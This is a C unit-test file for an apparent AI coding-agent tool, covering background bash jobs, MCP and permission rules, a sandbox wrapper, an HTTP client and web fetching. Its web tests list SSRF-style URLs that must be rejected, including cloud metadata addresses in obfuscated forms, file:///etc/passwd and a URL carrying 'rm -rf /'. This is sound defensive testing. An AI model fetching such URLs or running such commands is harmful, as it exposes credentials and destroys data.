    CHECK(!hook_match("pre edit x", "pre", "bash", NULL) && !hook_match("post bash x", "pre", "bash", NULL) && !hook_match("prebash x", "pre", "bash", NULL));
    CHECK(!hook_match("pre bash", "pre", "bash", NULL) && !hook_match("pre bash ", "pre", "bash", NULL));   /* no command */
    CHECK(hook_match("start make", "start", NULL, &hc) && !strcmp(hc, "make") && !hook_match("stop x", "start", NULL, NULL));
    CHECK(hook_match("post edit f", "post", "edit", NULL) && !hook_match(NULL, "pre", "bash", NULL));

    /* background bash: output is read in pieces, a job is stopped and its group is gone (real processes; all stopped at the end) */
    {
        bool saved_nc = tools_no_confirm; tools_no_confirm = true;
        cJSON *bj = cJSON_CreateObject();
        cJSON_AddStringToObject(bj, "command", "echo a; sleep 0.3; echo b");
        cJSON_AddBoolToObject(bj, "run_in_background", 1);
        sbuf o; sb_init(&o);
        CHECK(tools_execute("bash", bj, &o) == TOOL_OK && strstr(o.data, "started background job bg"));
        char id[16] = ""; int pid = 0;
        const char *ip = strstr(o.data, "job bg"); if (ip) sscanf(ip + 4, "%15[^ ]", id);
        const char *pp = strstr(o.data, "(pid "); if (pp) pid = atoi(pp + 5);
        cJSON_Delete(bj); sb_free(&o);
        cJSON *jj = cJSON_CreateObject();
        cJSON_AddStringToObject(jj, "job", id); cJSON_AddStringToObject(jj, "action", "output");
        sbuf r; sb_init(&r);
        tools_execute("bash_job", jj, &r);
        CHECK(strstr(r.data, "[job ") && strstr(r.data, "running") && pid > 0);   /* still going: nothing has been read yet */
        sb_clear(&r); usleep(700000);
        tools_execute("bash_job", jj, &r);
        CHECK(strstr(r.data, "b\n") && strstr(r.data, "exit code 0"));
        sb_clear(&r);
        tools_execute("bash_job", jj, &r);   /* the next read: only what is new */
        CHECK(strstr(r.data, "no new output") && !strstr(r.data, "b\n"));
        sb_clear(&r); cJSON_Delete(jj);
        /* a long job, stopped: its group is gone afterwards */
        cJSON *sj = cJSON_CreateObject();
        cJSON_AddStringToObject(sj, "command", "sleep 30");
        cJSON_AddBoolToObject(sj, "run_in_background", 1);
        tools_execute("bash", sj, &r);
        int pid2 = 0; char id2[16] = ""; const char *q = strstr(r.data, "job bg"); if (q) sscanf(q + 4, "%15[^ ]", id2);
        const char *pq = strstr(r.data, "(pid "); if (pq) pid2 = atoi(pq + 5);
        sb_clear(&r); cJSON_Delete(sj);
        cJSON *kj = cJSON_CreateObject();
        cJSON_AddStringToObject(kj, "job", id2); cJSON_AddStringToObject(kj, "action", "kill");
        CHECK(tools_execute("bash_job", kj, &r) == TOOL_OK && strstr(r.data, "stopped"));
        CHECK(pid2 > 0 && kill(-pid2, 0) == -1 && errno == ESRCH);   /* the group is gone */
        sb_clear(&r);
        CHECK(tools_execute("bash_job", kj, &r) == TOOL_ERROR && strstr(r.data, "no background job"));   /* and the job is forgotten */
        cJSON_Delete(kj); sb_free(&r);
        tools_no_confirm = saved_nc;
        tools_bg_kill_all();
    }

    /* MCP: the names the model sees, the text of a result, and the mcp permission rule (pure: no server is started) */
    {
        char *n1 = mcp_tool_name("fake", "echo"), *n2 = mcp_tool_name("my srv", "a.b c"), *n3 = mcp_tool_name("s", "tool_with_a_very_long_name_that_goes_on_and_on_and_on_past_sixty_four");
        CHECK(!strcmp(n1, "mcp__fake__echo") && !strcmp(n2, "mcp__my_srv__a_b_c"));
        CHECK(strlen(n3) == 64 && mcp_is_tool(n3) && strchr(n3, '_') && strcmp(n3, mcp_tool_name("s", "tool_with_a_very_long_name_that_goes_on_and_on_and_on_past_sixty_five")));
        free(n1); free(n2); free(n3);
        cJSON *res = cJSON_Parse("{\"content\":[{\"type\":\"text\",\"text\":\"a\"},{\"type\":\"image\",\"data\":\"x\"},{\"type\":\"text\",\"text\":\"b\"}]}");
        char *txt = mcp_content_text(res);
        CHECK(txt && !strcmp(txt, "a\n[image]\nb"));
        free(txt); cJSON_Delete(res);
        CHECK(perm_rule_verdict("mcp mcp__fake__echo", "mcp", "mcp__fake__echo") == VERDICT_ALLOW);
        CHECK(perm_rule_verdict("mcp mcp__fake__echo", "mcp", "mcp__fake__shout") == VERDICT_NONE);
        CHECK(perm_rule_verdict("deny mcp mcp__fake__*", "mcp", "mcp__fake__shout") == VERDICT_DENY);
        CHECK(perm_rule_verdict("ask mcp mcp__*", "mcp", "mcp__x__y") == VERDICT_ASK && perm_rule_verdict("deny bash rm *", "mcp", "rm") == VERDICT_NONE);
    }

    /* sub-agent files: a tool list limits the tools; none means all (the frontmatter is read by agents_load) */
    {
        agent_t ag; memset(&ag, 0, sizeof ag);
        ag.tools = xstrdup("read_file, grep");
        CHECK(agent_allows(&ag, "read_file") && agent_allows(&ag, "grep") && !agent_allows(&ag, "bash") && !agent_allows(&ag, "read_fil"));
        free(ag.tools); ag.tools = NULL;
        CHECK(agent_allows(&ag, "bash") && agent_allows(&ag, "web_fetch"));
        /* Claude Code's names for the same tools, and an agent whose list names none of ours */
        ag.tools = xstrdup("Read, Grep");
        CHECK(agent_allows(&ag, "read_file") && agent_allows(&ag, "grep") && !agent_allows(&ag, "bash") && agent_has_usable_tools(&ag));
        free(ag.tools); ag.tools = xstrdup("Write, Edit");
        CHECK(!agent_has_usable_tools(&ag));
        CHECK(agent_allows(&ag, "write_file") && agent_allows(&ag, "edit_file") && !agent_allows(&ag, "read_file"));   /* only a sub-agent in a copy is offered them */
        free(ag.tools); ag.tools = xstrdup("MultiEdit");
        CHECK(agent_allows(&ag, "edit_file") && !agent_allows(&ag, "write_file"));
        free(ag.tools); ag.tools = xstrdup("Writer, Edits");   /* only whole names */
        CHECK(!agent_allows(&ag, "write_file") && !agent_allows(&ag, "edit_file"));
        free(ag.tools); ag.tools = NULL;
        /* the model a file names: Claude Code's aliases mean the sub-agents' own model */
        ag.model = xstrdup("sonnet"); CHECK(agent_model_override(&ag) == NULL);
        free(ag.model); ag.model = xstrdup("haiku"); CHECK(agent_model_override(&ag) == NULL);
        free(ag.model); ag.model = xstrdup("inherit"); CHECK(agent_model_override(&ag) == NULL);
        free(ag.model); ag.model = xstrdup("qwen3:8b"); CHECK(agent_model_override(&ag) && !strcmp(agent_model_override(&ag), "qwen3:8b"));
        free(ag.model); ag.model = NULL; CHECK(agent_model_override(&ag) == NULL);
    }

    /* sandbox: the bwrap command quotes the directory and the command as one word each */
    {
        char *sc = sandbox_command("/p q", "echo 'a'");
        CHECK(sc && strstr(sc, "--bind '/p q' '/p q'") && strstr(sc, "--chdir '/p q'") && strstr(sc, "--ro-bind / /"));
        CHECK(sc && strstr(sc, "-- /bin/sh -c 'echo '") && strstr(sc, "'\\''a'"));   /* the quote inside is escaped */
        free(sc);
    }

    /* stream-json: one line per message, tool calls and results matched, system messages left out; input lines parsed */
    {
        cJSON *msgs = cJSON_Parse("["
            "{\"role\":\"user\",\"content\":\"hello\"},"
            "{\"role\":\"system\",\"content\":\"not in the stream\"},"
            "{\"role\":\"assistant\",\"content\":\"Running it.\",\"tool_calls\":[{\"function\":{\"name\":\"bash\",\"arguments\":\"{\\\"command\\\":\\\"ls\\\"}\"}}]},"
            "{\"role\":\"tool\",\"tool_name\":\"bash\",\"content\":\"a.c\"},"
            "{\"role\":\"tool\",\"tool_call_id\":\"call_x\",\"content\":\"named\"}]");
        stream_st st; memset(&st, 0, sizeof st);
        sbuf o; sb_init(&o);
        stream_messages(&st, msgs, 0, "sid", &o);
        int lines = 0; for (char *p = o.data; p && *p; p++) if (*p == '\n') lines++;
        CHECK(lines == 4);   /* the system message is not one of them */
        CHECK(strstr(o.data, "{\"session_id\":\"sid\",\"type\":\"user\",\"message\":{\"role\":\"user\",\"content\":\"hello\"}}"));
        CHECK(strstr(o.data, "\"type\":\"tool_use\",\"id\":\"toolu_2_0\",\"name\":\"bash\",\"input\":{\"command\":\"ls\"}"));
        CHECK(strstr(o.data, "\"tool_use_id\":\"toolu_2_0\",\"content\":\"a.c\""));   /* the oldest call not answered */
        CHECK(strstr(o.data, "\"tool_use_id\":\"call_x\",\"content\":\"named\""));
        CHECK(st.npend == 0);
        /* a second flush from message 4 on writes nothing new, and the state carries over */
        sb_clear(&o); stream_messages(&st, msgs, 5, "sid", &o); CHECK(o.len == 0);
        sb_free(&o); stream_reset(&st); cJSON_Delete(msgs);
        char *t1 = stream_input_text("{\"type\":\"user\",\"message\":{\"role\":\"user\",\"content\":\"plain\"}}");
        char *t2 = stream_input_text("{\"message\":{\"content\":[{\"type\":\"text\",\"text\":\"one\"},{\"type\":\"image\"},{\"type\":\"text\",\"text\":\"two\"}]}}");
        CHECK(t1 && !strcmp(t1, "plain") && t2 && !strcmp(t2, "one\ntwo"));
        CHECK(stream_input_text("not json") == NULL);
        free(t1); free(t2);
    }

    /* tool definitions are well-formed */
    cJSON *defs = tools_definitions();
    CHECK(cJSON_GetArraySize(defs) == 10);   /* the seven, bash_job, todo_write, and exit */
    cJSON *t; cJSON_ArrayForEach(t, defs) {
        cJSON *f = cJSON_GetObjectItem(t, "function");
        CHECK(cJSON_IsString(cJSON_GetObjectItem(f, "name")));
        CHECK(cJSON_IsObject(cJSON_GetObjectItem(cJSON_GetObjectItem(f, "parameters"), "properties")));
    }
    cJSON_Delete(defs);

    sb_free(&out);
    CHECK(chdir(old) == 0);
    char cmd[4200]; snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir); if (system(cmd)) {}
}

/* ---------- http client against a fake server ---------- */
/* forks a server that accepts one connection, reads request, sends response. Returns pid. */
static pid_t start_server(const char *response, int *port, char **req_out_path) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    int one = 1; setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct sockaddr_in a = {0}; a.sin_family = AF_INET; a.sin_addr.s_addr = htonl(INADDR_LOOPBACK); a.sin_port = 0;
    if (bind(s, (struct sockaddr*)&a, sizeof a) != 0) return -1;
    socklen_t al = sizeof a; getsockname(s, (struct sockaddr*)&a, &al); *port = ntohs(a.sin_port);
    listen(s, 1);
    static char reqpath[] = "/tmp/crowtest_req_XXXXXX";
    static int made = 0;
    if (!made) { int fd = mkstemp(reqpath); close(fd); made = 1; }
    *req_out_path = reqpath;
    pid_t pid = fork();
    if (pid == 0) {
        int c = accept(s, NULL, NULL);
        char buf[65536]; ssize_t n, total = 0;
        struct timeval tv = { 0, 300000 }; setsockopt(c, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
        while ((n = read(c, buf + total, sizeof buf - 1 - (size_t)total)) > 0) {
            total += n; buf[total] = 0;
            char *he = strstr(buf, "\r\n\r\n");
            if (he && !strcasestr(buf, "content-length:")) break;
            char *cl = strcasestr(buf, "content-length:");
            if (cl && he && total - (he + 4 - buf) >= atol(cl + 15)) break;
        }
        write_whole_file(reqpath, buf, (size_t)total);
        const char *r = response; size_t rl = strlen(r);
        /* send in small pieces to exercise the parser */
        while (rl) { size_t k = rl < 7 ? rl : 7; if (write(c, r, k) < 0) break; r += k; rl -= k; usleep(1000); }
        close(c); close(s); _exit(0);
    }
    close(s);
    return pid;
}

static int collect_line(const char *line, size_t len, void *ud) { sbuf *b = ud; sb_append(b, line, len); sb_putc(b, '|'); return 0; }
static int abort_line(const char *line, size_t len, void *ud) { (void)line; (void)len; int *n = ud; return ++*n >= 2; }

static void test_http(void) {
    int port; char *reqpath; char url[64];
    /* chunked NDJSON, streamed line delivery */
    pid_t p = start_server(
        "HTTP/1.1 200 OK\r\nContent-Type: application/x-ndjson\r\nTransfer-Encoding: chunked\r\n\r\n"
        "6\r\n{\"a\":1\r\n2\r\n}\n\r\nA\r\n{\"b\":2}\n{\"\r\n6\r\nc\":3}\n\r\n0\r\n\r\n", &port, &reqpath);
    snprintf(url, sizeof url, "http://127.0.0.1:%d", port);
    sbuf lines; sb_init(&lines); http_result res;
    int rc = http_request(url, "POST", "/api/chat", "{\"x\":1}", NULL, collect_line, &lines, &res);
    CHECK(rc == 0); CHECK(res.status == 200); CHECK(!res.aborted);
    CHECK_STR(lines.data, "{\"a\":1}|{\"b\":2}|{\"c\":3}|");
    waitpid(p, NULL, 0);
    size_t n; char *req = read_whole_file(reqpath, &n, 0);
    CHECK(strstr(req, "POST /api/chat HTTP/1.1\r\n") != NULL);
    CHECK(strstr(req, "Content-Length: 7\r\n") != NULL);
    CHECK(strstr(req, "\r\n\r\n{\"x\":1}") != NULL);
    free(req); sb_free(&lines);

    /* content-length body into sbuf */
    p = start_server("HTTP/1.1 404 Not Found\r\nContent-Length: 16\r\n\r\n{\"error\":\"nope\"}", &port, &reqpath);
    snprintf(url, sizeof url, "http://127.0.0.1:%d", port);
    sbuf body; sb_init(&body);
    rc = http_request(url, "GET", "/api/tags", NULL, &body, NULL, NULL, &res);
    CHECK(rc == 0); CHECK(res.status == 404); CHECK_STR(body.data, "{\"error\":\"nope\"}");
    waitpid(p, NULL, 0); sb_free(&body);

    /* callback abort */
    p = start_server("HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n2\r\n1\n\r\n2\r\n2\n\r\n2\r\n3\n\r\n0\r\n\r\n", &port, &reqpath);
    snprintf(url, sizeof url, "http://127.0.0.1:%d", port);
    int cnt = 0;
    rc = http_request(url, "GET", "/", NULL, NULL, abort_line, &cnt, &res);
    CHECK(rc == 0); CHECK(res.aborted); CHECK(cnt == 2);
    waitpid(p, NULL, 0);

    /* connection refused */
    rc = http_request("http://127.0.0.1:1", "GET", "/", NULL, NULL, NULL, NULL, &res);
    CHECK(rc < 0); CHECK(strstr(res.err, "connect") != NULL);
    /* a host without a scheme, the way OLLAMA_HOST is written: plain http */
    p = start_server("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}", &port, &reqpath);
    snprintf(url, sizeof url, "127.0.0.1:%d", port);
    sbuf got; sb_init(&got);
    rc = http_request(url, "GET", "/api/version", NULL, &got, NULL, NULL, &res);
    CHECK(rc == 0 && res.status == 200); CHECK_STR(got.data, "{}");
    waitpid(p, NULL, 0); sb_free(&got);
    /* https goes through the same client: refused like plain http, not "unsupported" */
    rc = http_request("https://127.0.0.1:1", "GET", "/", NULL, NULL, NULL, NULL, &res);
    CHECK(rc < 0); CHECK(strstr(res.err, "connect") != NULL);

    /* extra headers go out with the request (the hosted APIs' keys) */
    p = start_server("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}", &port, &reqpath);
    snprintf(url, sizeof url, "http://127.0.0.1:%d/v1", port);
    const char *extra[] = { "x-api-key: sk-test", "anthropic-version: 2023-06-01", NULL };
    http_headers = extra;
    rc = http_request(url, "POST", "/messages", "{}", NULL, NULL, NULL, &res);
    http_headers = NULL;
    CHECK(rc == 0 && res.status == 200);
    waitpid(p, NULL, 0);
    req = read_whole_file(reqpath, &n, 0);
    CHECK(strstr(req, "POST /v1/messages HTTP/1.1\r\n") != NULL);
    CHECK(strcasestr(req, "\r\nx-api-key: sk-test\r\n") != NULL && strcasestr(req, "\r\nanthropic-version: 2023-06-01\r\n") != NULL);
    free(req);
    unlink(reqpath);

    /* where a host setting points, and whether the way there is encrypted */
    char hn[64];
    CHECK(url_hostname("gpu-box:11434", hn, sizeof hn) && !strcmp(hn, "gpu-box"));
    CHECK(url_hostname("https://user@API.example.org:8443/v1", hn, sizeof hn) && !strcmp(hn, "api.example.org"));
    CHECK(url_hostname("http://[fd00::1]:8080/v1", hn, sizeof hn) && !strcmp(hn, "[fd00::1]"));
    CHECK(!url_hostname(":11434", hn, sizeof hn));
    CHECK(url_is_local("localhost") && url_is_local("http://127.0.0.1:11434") && url_is_local("[::1]:9") && url_is_local("0.0.0.0") && url_is_local(":11434") && url_is_local("http://LOCALHOST"));
    CHECK(!url_is_local("gpu-box:11434") && !url_is_local("http://10.0.0.5") && !url_is_local("http://127.evil.example/") && !url_is_local("https://api.x.ai/v1"));
    CHECK(url_cleartext("gpu-box:11434") && url_cleartext("http://x") && url_cleartext("HTTP://x") && !url_cleartext("https://x") && !url_cleartext("HTTPS://x"));
    /* what the host setting becomes: Ollama's port when http has none, the scheme's own for https */
    char *u;
    u = http_url("http://127.0.0.1:11434", "/api/chat"); CHECK_STR(u, "http://127.0.0.1:11434/api/chat"); free(u);
    u = http_url("localhost", "/api/tags"); CHECK_STR(u, "localhost:11434/api/tags"); free(u);   /* no scheme written in: libcurl's default is http */
    u = http_url("http://gpu-box", "/api/tags"); CHECK_STR(u, "http://gpu-box:11434/api/tags"); free(u);
    u = http_url("0.0.0.0:8080", "/x"); CHECK_STR(u, "0.0.0.0:8080/x"); free(u);
    u = http_url(":11500", "/x"); CHECK_STR(u, "127.0.0.1:11500/x"); free(u);
    u = http_url("gpu-box", "/api/chat"); CHECK_STR(u, "gpu-box:11434/api/chat"); free(u);
    u = http_url("http://[::1]", "/x"); CHECK_STR(u, "http://[::1]:11434/x"); free(u);
    u = http_url("http://[::1]:9000/", "/x"); CHECK_STR(u, "http://[::1]:9000/x"); free(u);
    u = http_url("https://ollama.example.org", "/api/chat"); CHECK_STR(u, "https://ollama.example.org/api/chat"); free(u);
    u = http_url("https://api.x.ai/v1/", "/chat/completions"); CHECK_STR(u, "https://api.x.ai/v1/chat/completions"); free(u);
    u = http_url("https://api.openai.com/v1", "models/gpt-5"); CHECK_STR(u, "https://api.openai.com/v1/models/gpt-5"); free(u);
}

/* ---------- misc util ---------- */
static void test_util(void) {
    setenv("HOME", "/home/tester", 1);
    char *e = expand_home("~/x/y"); CHECK_STR(e, "/home/tester/x/y"); free(e);
    e = expand_home("/abs"); CHECK_STR(e, "/abs"); free(e);
    e = expand_home("~"); CHECK_STR(e, "/home/tester"); free(e);
    /* a path under a directory, as the same path under another (a sub-agent's copy): whole components only */
    e = copy_path_map("/w/proj/src/a.c", "/w/proj", "/cfg/wt/1"); CHECK_STR(e, "/cfg/wt/1/src/a.c"); free(e);
    e = copy_path_map("/w/proj", "/w/proj", "/cfg/wt/1"); CHECK_STR(e, "/cfg/wt/1"); free(e);   /* the directory itself */
    e = copy_path_map("/w/proj/", "/w/proj", "/cfg/wt/1"); CHECK_STR(e, "/cfg/wt/1/"); free(e);
    e = copy_path_map("/w/proj/x", "/w/proj/", "/cfg/wt/1/"); CHECK_STR(e, "/cfg/wt/1/x"); free(e);   /* trailing slashes ignored */
    e = copy_path_map("/w/proj/x", "/w/proj//", "/cfg/wt/1//"); CHECK_STR(e, "/cfg/wt/1/x"); free(e);
    e = copy_path_map("/w/proj", "/w/proj/", "/cfg"); CHECK_STR(e, "/cfg"); free(e);
    CHECK(copy_path_map("/a/bc", "/a/b", "/c") == NULL && copy_path_map("/a/bc/d", "/a/b", "/c") == NULL);   /* a sibling with the same prefix */
    CHECK(copy_path_map("/a", "/a/b", "/c") == NULL && copy_path_map("/x/y", "/a/b", "/c") == NULL);   /* above it, elsewhere */
    CHECK(copy_path_map("/a/b", "/", "/c") == NULL && copy_path_map("/a/b", "//", "/c") == NULL);   /* "/" is everything: never mapped */
    CHECK(copy_path_map("a/b", "/a", "/c") == NULL && copy_path_map("src/x", "/w/proj", "/c") == NULL);   /* a relative path is already in the copy */
    CHECK(copy_path_map("/a/b", "a", "/c") == NULL && copy_path_map(NULL, "/a", "/c") == NULL && copy_path_map("/a", NULL, "/c") == NULL && copy_path_map("/a", "/a", NULL) == NULL);
    char dir[] = "/tmp/crowtest_u_XXXXXX"; CHECK(mkdtemp(dir) != NULL);
    char deep[300]; snprintf(deep, sizeof deep, "%s/a/b/c", dir);
    CHECK(mkdir_p(deep) == 0); CHECK(is_dir(deep));
    char f[400]; snprintf(f, sizeof f, "%s/f", deep);
    CHECK(write_whole_file(f, "hi", 2) == 0); size_t n; char *d = read_whole_file(f, &n, 0); CHECK(n == 2); CHECK_STR(d, "hi"); free(d);
    d = read_whole_file(f, &n, 1); CHECK(n == 1); free(d);   /* cap honoured */
    /* atomic replace: the file is swapped in whole, keeps its mode, and leaves no litter */
    CHECK(chmod(f, 0640) == 0);
    CHECK(write_whole_file_atomic(f, "replaced", 8) == 0);
    d = read_whole_file(f, &n, 0); CHECK(n == 8); CHECK_STR(d, "replaced"); free(d);
    struct stat sb; CHECK(stat(f, &sb) == 0 && (sb.st_mode & 07777) == 0640);
    DIR *dp = opendir(deep); int stray = 0; struct dirent *de;
    while (dp && (de = readdir(dp))) if (strstr(de->d_name, ".tmp")) stray++;
    if (dp) closedir(dp);
    CHECK(stray == 0);
    char nf[400]; snprintf(nf, sizeof nf, "%s/new", deep);
    CHECK(write_whole_file_atomic(nf, "", 0) == 0 && is_file(nf));   /* creates it too */
    CHECK(write_whole_file_atomic("/nope/nowhere/x", "x", 1) != 0);  /* and reports failure */
    char cmd[400]; snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir); if (system(cmd)) {}
}

/* ---------- a shell command's fold head ---------- */
static void test_cmd_head(void) {
    char out[64]; int more;
    more = cmd_head("ls -la", 40, out, sizeof out); CHECK(more == 0); CHECK_STR(out, "ls -la");
    more = cmd_head("ls\n", 40, out, sizeof out); CHECK(more == 0); CHECK_STR(out, "ls");          /* a trailing newline is no line */
    more = cmd_head("a\nb", 40, out, sizeof out); CHECK(more == 1); CHECK_STR(out, "a");
    more = cmd_head("a\nb\n", 40, out, sizeof out); CHECK(more == 1);
    more = cmd_head("a\n\nb", 40, out, sizeof out); CHECK(more == 2);                        /* a blank line in the middle counts */
    more = cmd_head("a\n\n\n", 40, out, sizeof out); CHECK(more == 0);                       /* trailing blank lines do not */
    more = cmd_head("\n\n  set -e\n  make", 40, out, sizeof out); CHECK(more == 1); CHECK_STR(out, "set -e");   /* leading blanks go */
    more = cmd_head("cat <<EOF\r\nx\r\nEOF", 40, out, sizeof out); CHECK(more == 2); CHECK_STR(out, "cat <<EOF");   /* no \r left */
    more = cmd_head("echo\tx\x01y\nz", 40, out, sizeof out); CHECK_STR(out, "echo x y");   /* tab and controls become spaces */
    more = cmd_head("abcdefghijklmnop\nz", 10, out, sizeof out); CHECK(more == 1); CHECK_STR(out, "abcdefghi\xe2\x80\xa6");   /* cut, with an ellipsis */
    more = cmd_head("äöüäöüäöü\nz", 4, out, sizeof out); CHECK(more == 1); CHECK_STR(out, "äöü\xe2\x80\xa6");   /* cut on a character, counted in columns */
    more = cmd_head("abc\nz", 3, out, sizeof out); CHECK_STR(out, "abc");                     /* exactly fits: no ellipsis */
    char small[4]; more = cmd_head("abcdef\nz", 10, small, sizeof small); CHECK(more == 1); CHECK(strlen(small) < sizeof small);   /* a small buffer is never overrun */
}

/* ---------- URLs and HTML (web_fetch) ---------- */
static void test_web(void) {
    CHECK(url_ok("https://www.postgresql.org/docs/17/runtime-config-client.html"));
    CHECK(url_ok("http://localhost:8000/x"));
    CHECK(!url_ok("ftp://example.org/x"));
    CHECK(!url_ok("file:///etc/passwd"));
    CHECK(!url_ok("https://example.org/a b"));            /* whitespace */
    CHECK(!url_ok("https://example.org/a\nrm -rf /"));    /* control characters */
    CHECK(!url_ok("https://"));                           /* no host */
    CHECK(!url_ok("http://169.254.169.254/latest/meta-data/"));   /* cloud metadata */
    CHECK(!url_ok("http://metadata.google.internal/computeMetadata/v1/"));
    CHECK(!url_ok("http://169.254.169.254./latest/meta-data/"));  /* trailing dot */
    CHECK(!url_ok("http://2852039166/"));                         /* decimal */
    CHECK(!url_ok("http://0xa9fea9fe/"));                         /* hex */
    CHECK(!url_ok("http://0251.0376.0251.0376/"));                /* octal */
    CHECK(!url_ok("http://169.254.1.1:80/"));                     /* link-local range */
    CHECK(!url_ok("HTTP://169.254.169.254/"));
    CHECK(!url_ok("http://[::ffff:169.254.169.254]/"));
    CHECK(!url_ok("http://[::ffff:a9fe:a9fe]/"));
    CHECK(!url_ok("http://[64:ff9b::a9fe:a9fe]/"));               /* NAT64 */
    CHECK(!url_ok("http://[fd00:ec2::254]/"));
    CHECK(!url_ok("http://[fd00:0ec2::254]/"));                   /* the same address, spelled otherwise */
    CHECK(!url_ok("http://[fd00:ec2:0:0:0:0:0:254]:80/"));
    CHECK(!url_ok("http://[FD00:EC2::254]/"));
    CHECK(!url_ok("http://metadata.google.internal./x"));
    CHECK(!url_ok("http://METADATA.goog/x"));
    CHECK(url_ok("http://[2001:db8:a9fe::1]/x"));                 /* a9fe elsewhere in an address is not the range */
    CHECK(url_ok("http://192.168.1.10:8080/x"));
    CHECK(url_ok("http://[::1]:8080/x"));
    CHECK(url_ok("https://user@example.org/x"));
    CHECK(url_ok("https://169.254.example.org/x"));               /* a name, not an address */
    {   /* a long userinfo must not hide the host behind it */
        char big[1200] = "http://";
        memset(big + 7, 'a', 600);
        strcpy(big + 607, "@169.254.169.254/x");
        CHECK(!url_ok(big));
    }
    CHECK(!url_ok(NULL));

    char h[64];
    CHECK(url_host("https://Docs.Example.ORG/a/b?q=1", h, sizeof h)); CHECK_STR(h, "docs.example.org");
    CHECK(url_host("http://127.0.0.1:8000", h, sizeof h)); CHECK_STR(h, "127.0.0.1:8000");
    CHECK(url_host("https://user@example.org/x", h, sizeof h)); CHECK_STR(h, "example.org");
    CHECK(!url_host("not-a-url", h, sizeof h));

    /* script/style/comments dropped, entities decoded, blocks broken, <pre> fenced */
    const char *page =
        "<!doctype html><html><head><title>Keycloak &amp; you</title>"
        "<style>body{color:red}</style></head><body>"
        "<!-- a comment --><h1>Admin REST API</h1>"
        "<p>Use <code>GET /admin/realms/{realm}/users</code> to list users.</p>"
        "<ul><li>first</li><li>second</li></ul>"
        "<pre>curl -H 'Authorization: Bearer $TOKEN' \\\n  https://kc/admin</pre>"
        "<script>var x = '<p>not text</p>';</script>"
        "<p>See <a href=\"https://www.keycloak.org/docs\">the docs</a> or <a href=\"/downloads\">downloads</a>.</p>"
        "</body></html>";
    char *t = html_to_text(page, strlen(page), "https://kc.example.org");
    CHECK(strstr(t, "Keycloak & you") != NULL);              /* title kept, entity decoded */
    CHECK(strstr(t, "Admin REST API") != NULL);
    CHECK(strstr(t, "GET /admin/realms/{realm}/users") != NULL);
    CHECK(strstr(t, "- first") != NULL && strstr(t, "- second") != NULL);
    CHECK(strstr(t, "```") != NULL);                          /* <pre> fenced */
    CHECK(strstr(t, "Bearer $TOKEN") != NULL);
    CHECK(strstr(t, "\n  https://kc/admin") != NULL);         /* <pre> whitespace kept */
    CHECK(strstr(t, "the docs (https://www.keycloak.org/docs)") != NULL);
    CHECK(strstr(t, "(https://kc.example.org/downloads)") != NULL);   /* rooted href resolved against the page */
    CHECK(strstr(t, "color:red") == NULL);                    /* <style> gone */
    CHECK(strstr(t, "not text") == NULL);                     /* <script> gone */
    CHECK(strstr(t, "a comment") == NULL);
    CHECK(strstr(t, "<p>") == NULL && strstr(t, "</html>") == NULL);
    CHECK(strstr(t, "\n\n\n") == NULL);                       /* blank lines collapsed */
    free(t);

    /* --- search results --- */
    char *e2 = url_encode("keycloak admin rest api & \"more\"");
    CHECK_STR(e2, "keycloak+admin+rest+api+%26+%22more%22"); free(e2);
    e2 = url_decode("https%3A%2F%2Fx.org%2Fa+b", strlen("https%3A%2F%2Fx.org%2Fa+b"));
    CHECK_STR(e2, "https://x.org/a b"); free(e2);

    /* the shape every engine has: title link, the same href again as display URL and snippet,
     * behind a redirect wrapper, mixed with the engine's own navigation links */
    const char *serp =
        "<html><body>"
        "<a href=\"/html/?q=x&kl=us-en\">US (English)</a>"
        "<a class=\"result__a\" href=\"//duck.example/l/?uddg=https%3A%2F%2Fwww.keycloak.org%2Fdocs&rut=ab\">Keycloak Docs</a>"
        "<a href=\"//duck.example/l/?uddg=https%3A%2F%2Fwww.keycloak.org%2Fdocs&rut=ab\">www.keycloak.org/docs</a>"
        "<a href=\"//duck.example/l/?uddg=https%3A%2F%2Fwww.keycloak.org%2Fdocs&rut=ab\">Documentation for Keycloak, the open source identity and access management solution.</a>"
        "<a href=\"https://example.org/second\">Second hit</a>"
        "<a href=\"https://duck.example/settings\">Settings</a>"
        "</body></html>";
    int found = -1;
    char *res = search_results_text(serp, strlen(serp), "https://duck.example/html/?q=x", 10, &found);
    CHECK(found == 2);
    CHECK(strstr(res, "1. Keycloak Docs") != NULL);
    CHECK(strstr(res, "https://www.keycloak.org/docs") != NULL);            /* redirect unwrapped */
    CHECK(strstr(res, "duckduckgo") == NULL && strstr(res, "uddg") == NULL);
    CHECK(strstr(res, "Documentation for Keycloak, the open source") != NULL);   /* prose became the snippet */
    CHECK(strstr(res, "1. www.keycloak.org") == NULL);                      /* the display-URL repeat is not a result of its own */
    CHECK(strstr(res, "2. Second hit") != NULL);
    CHECK(strstr(res, "Settings") == NULL);                                 /* the engine's own pages dropped */
    free(res);
    res = search_results_text(serp, strlen(serp), "https://duck.example/html/?q=x", 1, &found);
    CHECK(found == 1 && strstr(res, "Second hit") == NULL);                 /* max_results honoured */
    free(res);
    res = search_results_text("<html><body>nothing here</body></html>", 38, "https://duck.example/", 10, &found);
    CHECK(found == 0 && res && !*res);                                      /* a page with no results says so */
    free(res);

    /* numeric entities, a bare '<', and text that is not really HTML */
    const char *odd = "<p>a &lt; b &#65;&#x42; &nosuch; 3 < 4</p>";
    t = html_to_text(odd, strlen(odd), NULL);
    CHECK(strstr(t, "a < b AB &nosuch; 3 < 4") != NULL);
    free(t);
}

/* ---------- permission modes ---------- */
static void test_modes_body(void *ud) {
    (void)ud;
    char dir[] = "/tmp/crowtest_m_XXXXXX"; CHECK(mkdtemp(dir) != NULL);
    char old[4096]; CHECK(getcwd(old, sizeof old) != NULL); CHECK(chdir(dir) == 0);
    tools_reset_permissions();
    g_cfg.interactive = false;
    sbuf out; sb_init(&out); cJSON *a;

    /* plan mode: edits denied with an explanation, reads still work */
    g_cfg.mode = MODE_PLAN;
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "p.txt"); cJSON_AddStringToObject(a, "content", "x");
    CHECK(tools_execute("write_file", a, &out) == TOOL_DENIED); cJSON_Delete(a);
